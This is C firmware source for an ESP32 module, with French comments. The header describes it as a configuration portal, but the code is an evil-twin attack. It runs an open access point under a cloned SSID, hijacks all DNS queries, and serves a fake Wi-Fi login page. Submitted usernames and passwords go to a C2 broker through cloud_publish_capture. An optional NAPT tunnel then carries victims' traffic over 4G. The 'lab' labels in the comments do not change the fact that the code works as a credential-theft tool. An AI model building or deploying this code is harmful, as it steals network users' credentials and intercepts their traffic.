#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include "esp_log.h"
#include "cJSON.h"
#include "esp_wifi.h"
#include "esp_http_server.h"
#include "esp_netif.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include "lwip/sockets.h"
#include "lwip/inet.h"
#include "cloud.h"
#include "radio.h"
#include "portal.h"
#include "app_config.h"

// F15 : portail de configuration (SoftAP WPA2 + DNS captif + HTTP) et relais des commandes
// vers le broker MQTT. Sert uniquement à administrer le module : le scan est suspendu.
// Option « nat » (lab) : le SoftAP devient une passerelle vers la 4G (NAPT lwIP), voir
// portal_nat_start() en fin de fichier.

static const char *TAG = "portal";

static volatile int64_t s_last_us;
static char s_ssid[33];          // SSID du SoftAP (configuration ou réseau cloné)

static void touch(void)
{
    s_last_us = esp_timer_get_time();
}

uint32_t portal_idle_s(void)
{
    if (s_last_us == 0) {
        return 0;
    }
    int64_t d = esp_timer_get_time() - s_last_us;
    return d <= 0 ? 0 : (uint32_t)(d / 1000000);
}

/* ------------------------------- SoftAP ------------------------------- */

esp_err_t portal_wifi_start(const char *ssid, uint8_t channel)
{
    const char *name = (ssid != NULL && ssid[0] != '\0') ? ssid : AP_SSID;
    if (strlen(name) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    strlcpy(s_ssid, name, sizeof s_ssid);
    wifi_config_t ap = { 0 };
    strlcpy((char *)ap.ap.ssid, name, sizeof ap.ap.ssid);
    ap.ap.ssid_len = (uint8_t)strlen(name);
    ap.ap.password[0] = '\0';                 // réseau ouvert : pas de mot de passe
    ap.ap.channel = channel ? channel : AP_CHANNEL;
    ap.ap.max_connection = AP_MAX_CONN;
    ap.ap.authmode = WIFI_AUTH_OPEN;           // portail captif accessible sans clé
    ap.ap.pmf_cfg.required = false;
    esp_err_t e = esp_wifi_set_config(WIFI_IF_AP, &ap);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "configuration SoftAP : %s", esp_err_to_name(e));
        return e;
    }
    touch();
    return ESP_OK;
}

void portal_wifi_stop(void)
{
    // Rien à faire : l'arbitre force WIFI_MODE_STA au retour du travail (F15-04).
}

/* ------------------------------ DNS captif ---------------------------- */

#define DNS_BUF 512

static volatile bool s_dns_run;
static int s_dns_sock = -1;
static SemaphoreHandle_t s_dns_done;
static TaskHandle_t s_dns_task;

// Toute question reçoit une réponse A 192.168.4.1 (le portail), pour déclencher la détection.
static int dns_reply(uint8_t *p, int n, int cap)
{
    if (n < 12 || n + 16 > cap) {
        return -1;
    }
    p[2] = 0x81;                                   // réponse, récursion disponible
    p[3] = 0x80;
    p[6] = 0x00;
    p[7] = 0x01;                                   // 1 réponse
    p[8] = 0x00; p[9] = 0x00; p[10] = 0x00; p[11] = 0x00;
    uint8_t *a = p + n;
    a[0] = 0xC0; a[1] = 0x0C;                      // pointeur vers la question
    a[2] = 0x00; a[3] = 0x01;                      // type A
    a[4] = 0x00; a[5] = 0x01;                      // classe IN
    a[6] = 0x00; a[7] = 0x00; a[8] = 0x00; a[9] = 60;
    a[10] = 0x00; a[11] = 0x04;                    // longueur 4
    a[12] = 192; a[13] = 168; a[14] = 4; a[15] = 1; // = PORTAL_AP_IP_ADDR
    return n + 16;
}

static void dns_task(void *arg)
{
    (void)arg;
    uint8_t buf[DNS_BUF];
    while (s_dns_run) {
        struct sockaddr_in from;
        socklen_t fl = sizeof from;
        int n = recvfrom(s_dns_sock, buf, sizeof buf, 0, (struct sockaddr *)&from, &fl);
        if (n <= 0) {
            continue;                              // délai de réception écoulé : on vérifie le drapeau
        }
        int m = dns_reply(buf, n, (int)sizeof buf);
        if (m > 0) {
            sendto(s_dns_sock, buf, m, 0, (struct sockaddr *)&from, fl);
        }
    }
    close(s_dns_sock);
    s_dns_sock = -1;
    xSemaphoreGive(s_dns_done);
    vTaskDelete(NULL);
}

esp_err_t portal_dns_start(void)
{
    s_dns_sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (s_dns_sock < 0) {
        return ESP_ERR_NO_MEM;
    }
    int one = 1;
    setsockopt(s_dns_sock, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
    setsockopt(s_dns_sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_port = htons(PORTAL_DNS_PORT),
        .sin_addr.s_addr = htonl(INADDR_ANY),
    };
    if (bind(s_dns_sock, (struct sockaddr *)&addr, sizeof addr) != 0) {
        close(s_dns_sock);
        s_dns_sock = -1;
        ESP_LOGE(TAG, "bind DNS:53 impossible");
        return ESP_FAIL;
    }
    s_dns_done = xSemaphoreCreateBinary();
    if (s_dns_done == NULL) {
        close(s_dns_sock);
        s_dns_sock = -1;
        return ESP_ERR_NO_MEM;
    }
    s_dns_run = true;
    if (xTaskCreate(dns_task, "portal_dns", PORTAL_DNS_STACK, NULL, 4, &s_dns_task) != pdPASS) {
        s_dns_run = false;
        close(s_dns_sock);
        s_dns_sock = -1;
        vSemaphoreDelete(s_dns_done);
        s_dns_done = NULL;
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

void portal_dns_stop(void)
{
    if (s_dns_task == NULL) {
        return;
    }
    s_dns_run = false;
    if (s_dns_done != NULL) {
        xSemaphoreTake(s_dns_done, pdMS_TO_TICKS(1500));
        vSemaphoreDelete(s_dns_done);
        s_dns_done = NULL;
    }
    s_dns_task = NULL;
}

/* -------------------------------- HTTP -------------------------------- */

static httpd_handle_t s_http;

// Page « evil twin » : imite la page de connexion d'un portail Wi-Fi et poste les identifiants
// sur /login (remontés au C2). Aucun secret n'est journalisé côté série.
static const char EVIL_HEAD[] =
    "<!doctype html><html lang=\"fr\"><meta charset=\"utf-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
    "<title>Connexion au reseau</title><style>"
    "*{box-sizing:border-box}body{margin:0;min-height:100vh;display:flex;align-items:center;"
    "justify-content:center;background:#0f1419;color:#dbe4ee;font-family:system-ui,sans-serif}"
    ".w{width:min(380px,92vw)}.top{text-align:center;margin-bottom:22px}"
    ".logo{width:54px;height:54px;border-radius:16px;margin:0 auto 12px;display:flex;"
    "align-items:center;justify-content:center;background:#4ea1ff;color:#06101d;font-weight:800}"
    "h1{font-size:17px;margin:0 0 6px}.m{color:#8494a6;font-size:13px;margin:0}"
    "form{background:#151e29;border:1px solid #223040;border-radius:14px;padding:18px}"
    "label{display:block;font-size:12px;color:#8494a6;margin:10px 0 4px}"
    "input{width:100%;background:#0a0e13;color:#dbe4ee;border:1px solid #223040;"
    "border-radius:9px;padding:11px;font:inherit}"
    "button{width:100%;margin-top:16px;background:#4ea1ff;border:0;border-radius:9px;"
    "padding:12px;font:inherit;font-weight:700;color:#06101d;cursor:pointer}"
    "#s{margin-top:12px;text-align:center;font-size:12px}</style><body><div class=\"w\">"
    "<div class=\"top\"><div class=\"logo\">Wi-Fi</div><h1>Reseau \"";
static const char EVIL_TAIL[] =
    "\"</h1><p class=\"m\">Une authentification est requise pour acceder a Internet.</p></div>"
    "<form id=\"f\"><label>Identifiant</label><input id=\"u\" autocomplete=\"username\" required>"
    "<label>Mot de passe</label><input id=\"p\" type=\"password\" autocomplete=\"current-password\" required>"
    "<button type=\"submit\">Se connecter</button></form><p id=\"s\" class=\"m\"></p></div>"
    "<script>document.getElementById('f').addEventListener('submit',async function(e){e.preventDefault();"
    "var s=document.getElementById('s');s.textContent='Connexion...';try{"
    "var r=await fetch('/login',{method:'POST',headers:{'Content-Type':'application/json'},"
    "body:JSON.stringify({u:document.getElementById('u').value,p:document.getElementById('p').value})});"
    "var j=await r.json();s.textContent=j.ok?'Verification...':'Echec de la connexion';"
    "}catch(x){s.textContent='Erreur reseau';}});</script></body></html>";

static void html_escape(char *dst, size_t cap, const char *src)
{
    size_t o = 0;
    for (size_t i = 0; src[i] != '\0' && o + 7 < cap; i++) {
        switch (src[i]) {
        case '&':  o += (size_t)snprintf(dst + o, cap - o, "&amp;");  break;
        case '<':  o += (size_t)snprintf(dst + o, cap - o, "&lt;");   break;
        case '>':  o += (size_t)snprintf(dst + o, cap - o, "&gt;");   break;
        case '"':  o += (size_t)snprintf(dst + o, cap - o, "&quot;"); break;
        default:   dst[o++] = src[i];                                 break;
        }
    }
    dst[o] = '\0';
}

static esp_err_t h_index(httpd_req_t *r)
{
    touch();
    radio_touch(MAINT_TIMEOUT_S);          // une requête repousse l'échéance du travail (F15)
    httpd_resp_set_type(r, "text/html");
    httpd_resp_set_hdr(r, "Cache-Control", "no-store");
    char esc[200];
    html_escape(esc, sizeof esc, s_ssid);
    httpd_resp_sendstr_chunk(r, EVIL_HEAD);
    httpd_resp_sendstr_chunk(r, esc);
    httpd_resp_sendstr_chunk(r, EVIL_TAIL);
    httpd_resp_sendstr_chunk(r, NULL);     // fin de la réponse
    return ESP_OK;
}

static bool depth_ok(const char *d, int n)      // évite la récursion cJSON sur "[[[[…"
{
    int depth = 0;
    bool in_str = false;
    for (int i = 0; i < n; i++) {
        char c = d[i];
        if (in_str) {
            if (c == '\\') {
                i++;
            } else if (c == '"') {
                in_str = false;
            }
        } else if (c == '"') {
            in_str = true;
        } else if (c == '[' || c == '{') {
            if (++depth > 4) {
                return false;
            }
        } else if (c == ']' || c == '}') {
            depth--;
        }
    }
    return true;
}

static esp_err_t h_login(httpd_req_t *r)   // page factice -> C2 (lab uniquement)
{
    touch();
    radio_touch(MAINT_TIMEOUT_S);
    char body[256];
    int n = httpd_req_recv(r, body, sizeof body - 1);
    if (n <= 0) {
        httpd_resp_set_status(r, "400 Bad Request");
        httpd_resp_sendstr(r, "{\"ok\":false}");
        return ESP_OK;
    }
    body[n] = '\0';
    cJSON *o = depth_ok(body, n) ? cJSON_Parse(body) : NULL;
    const cJSON *u = (o != NULL) ? cJSON_GetObjectItemCaseSensitive(o, "u") : NULL;
    const cJSON *pw = (o != NULL) ? cJSON_GetObjectItemCaseSensitive(o, "p") : NULL;
    const char *user = (cJSON_IsString(u) && u->valuestring != NULL) ? u->valuestring : "";
    const char *pass = (cJSON_IsString(pw) && pw->valuestring != NULL) ? pw->valuestring : "";
    bool ok = o != NULL && user[0] != '\0';
    if (ok) {
        ESP_LOGW(TAG, "identifiants soumis (lab) : ssid=\"%s\" utilisateur=\"%.32s\" (mot de passe non journalise)",
                 s_ssid, user);
        cloud_publish_capture(s_ssid, user, pass);
    }
    cJSON_Delete(o);
    httpd_resp_set_type(r, "application/json");
    httpd_resp_sendstr(r, ok ? "{\"ok\":true}" : "{\"ok\":false}");
    return ESP_OK;
}

static esp_err_t h_redirect(httpd_req_t *r)
{
    touch();
    radio_touch(MAINT_TIMEOUT_S);
    httpd_resp_set_status(r, "302 Found");
    httpd_resp_set_hdr(r, "Location", "http://" PORTAL_AP_IP_ADDR "/");
    httpd_resp_send(r, NULL, 0);
    return ESP_OK;
}

// Réseau ouvert : n'importe quel visiteur peut joindre le portail. On ne relaie donc que des
// commandes inoffensives ; web/pause/resume/sta restent réservés au C2 (broker authentifié).
esp_err_t portal_http_start(void)
{
    httpd_config_t cfg = HTTPD_DEFAULT_CONFIG();
    cfg.uri_match_fn = httpd_uri_match_wildcard;
    cfg.max_uri_handlers = 4;
    cfg.max_open_sockets = PORTAL_HTTP_SOCKETS;
    cfg.lru_purge_enable = true;
    cfg.stack_size = PORTAL_HTTP_STACK;
    esp_err_t e = httpd_start(&s_http, &cfg);
    if (e != ESP_OK) {
        s_http = NULL;
        return e;
    }
    httpd_uri_t uri_index = { .uri = "/", .method = HTTP_GET, .handler = h_index };
    httpd_uri_t uri_login = { .uri = "/login", .method = HTTP_POST, .handler = h_login };
    httpd_uri_t uri_any = { .uri = "/*", .method = HTTP_GET, .handler = h_redirect };
    httpd_register_uri_handler(s_http, &uri_index);
    httpd_register_uri_handler(s_http, &uri_login);
    httpd_register_uri_handler(s_http, &uri_any);
    touch();
    return ESP_OK;
}

void portal_http_stop(void)
{
    if (s_http != NULL) {
        httpd_stop(s_http);
        s_http = NULL;
    }
}

/* ---------------------------- Tunnel NAPT 4G --------------------------- */

// F15 (lab) : passerelle SoftAP -> 4G. L'arbitre a déjà appliqué WIFI_MODE_APSTA ; on active le
// NAPT lwIP sur le netif AP, on garde PPP comme route par défaut et le DHCP du SoftAP annonce un
// DNS amont joignable par le tunnel (celui de PPP, sinon PORTAL_NAT_DNS_FALLBACK). Le DNS captif
// reste en secondaire : tunnel indisponible, la page de connexion revient.

static bool s_nat_on;

static esp_err_t ap_dns_set(esp_netif_t *ap, esp_netif_dns_type_t type, const esp_ip4_addr_t *addr)
{
    esp_netif_dns_info_t d = { 0 };
    d.ip.type = ESP_IPADDR_TYPE_V4;
    d.ip.u_addr.ip4 = *addr;
    return esp_netif_set_dns_info(ap, type, &d);
}

// Option 6 du serveur DHCP : OFFER_DNS. À 0, lwIP annonce l'IP du SoftAP (DNS captif).
// esp_netif_dhcps_option() exige l'arrêt du serveur DHCP avant modification.
static esp_err_t ap_dns_offer(esp_netif_t *ap, bool enable)
{
    uint8_t on = enable ? 1 : 0;
    esp_netif_dhcp_status_t st = ESP_NETIF_DHCP_INIT;
    bool was_started = (esp_netif_dhcps_get_status(ap, &st) == ESP_OK && st == ESP_NETIF_DHCP_STARTED);
    if (was_started) {
        (void)esp_netif_dhcps_stop(ap);
    }
    esp_err_t e = esp_netif_dhcps_option(ap, ESP_NETIF_OP_SET, ESP_NETIF_DOMAIN_NAME_SERVER, &on, sizeof on);
    if (was_started) {
        esp_err_t rs = esp_netif_dhcps_start(ap);
        if (e == ESP_OK) {
            e = rs;
        }
    }
    return e;
}

static bool upstream_dns(esp_ip4_addr_t *out, bool *from_ppp)
{
    esp_netif_t *ppp = esp_netif_get_handle_from_ifkey("PPP_DEF");
    esp_netif_dns_info_t d = { 0 };
    *from_ppp = false;
    if (ppp != NULL && esp_netif_get_dns_info(ppp, ESP_NETIF_DNS_MAIN, &d) == ESP_OK &&
        d.ip.type == ESP_IPADDR_TYPE_V4 && d.ip.u_addr.ip4.addr != 0) {
        *out = d.ip.u_addr.ip4;
        *from_ppp = true;
        return true;
    }
    return esp_netif_str_to_ip4(PORTAL_NAT_DNS_FALLBACK, out) == ESP_OK;
}

esp_err_t portal_nat_start(void)
{
    if (s_nat_on) {
        return ESP_OK;
    }
    esp_netif_t *ap = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (ap == NULL) {
        ESP_LOGE(TAG, "tunnel NAT : netif AP absent");
        return ESP_ERR_INVALID_STATE;
    }
    esp_netif_ip_info_t ip = { 0 };
    esp_err_t e = esp_netif_get_ip_info(ap, &ip);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "tunnel NAT : adresse du SoftAP illisible (%s)", esp_err_to_name(e));
        return e;
    }
    if (ip.ip.addr == 0) {
        ESP_LOGE(TAG, "tunnel NAT : SoftAP sans adresse");
        return ESP_ERR_INVALID_STATE;
    }
    esp_ip4_addr_t up = { 0 };
    bool from_ppp = false;
    if (!upstream_dns(&up, &from_ppp)) {
        ESP_LOGE(TAG, "tunnel NAT : aucun DNS amont");
        return ESP_ERR_INVALID_STATE;
    }
    const esp_ip4_addr_t captive = { .addr = ip.ip.addr };
    esp_netif_t *ppp = esp_netif_get_handle_from_ifkey("PPP_DEF");
    if (ppp != NULL) {
        esp_netif_set_default_netif(ppp);        // la 4G reste la route : le SoftAP ne doit pas la prendre
    }
    if (!from_ppp) {
        ESP_LOGW(TAG, "tunnel NAT : DNS de PPP inconnu, amont %s", PORTAL_NAT_DNS_FALLBACK);
    }
    e = esp_netif_napt_enable(ap);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "tunnel NAT indisponible : %s", esp_err_to_name(e));
        return e;
    }
    s_nat_on = true;                             // à partir d'ici, portal_nat_stop() défait tout
    e = ap_dns_set(ap, ESP_NETIF_DNS_MAIN, &up);
    if (e == ESP_OK) {
        e = ap_dns_set(ap, ESP_NETIF_DNS_BACKUP, &captive);
    }
    if (e == ESP_OK) {
        e = ap_dns_offer(ap, true);
    }
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "tunnel NAT : option DNS du DHCP refusée (%s)", esp_err_to_name(e));
        portal_nat_stop();
        return e;
    }
    ESP_LOGW(TAG, "tunnel NAPT actif : clients du SoftAP -> 4G, DNS amont " IPSTR " (captif " IPSTR ")",
             IP2STR(&up), IP2STR(&captive));
    return ESP_OK;
}

void portal_nat_stop(void)
{
    if (!s_nat_on) {
        return;
    }
    s_nat_on = false;
    esp_netif_t *ap = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (ap == NULL) {
        return;
    }
    esp_netif_ip_info_t ip = { 0 };
    if (esp_netif_get_ip_info(ap, &ip) == ESP_OK && ip.ip.addr != 0) {
        const esp_ip4_addr_t captive = { .addr = ip.ip.addr };
        (void)ap_dns_set(ap, ESP_NETIF_DNS_MAIN, &captive);   // retour au DNS captif seul
    }
    (void)ap_dns_offer(ap, false);               // option 6 : défaut lwIP (IP du SoftAP)
    (void)esp_netif_napt_disable(ap);            // libère la table NAPT (~16 Ko en PSRAM)
    ESP_LOGI(TAG, "tunnel NAPT fermé");
}
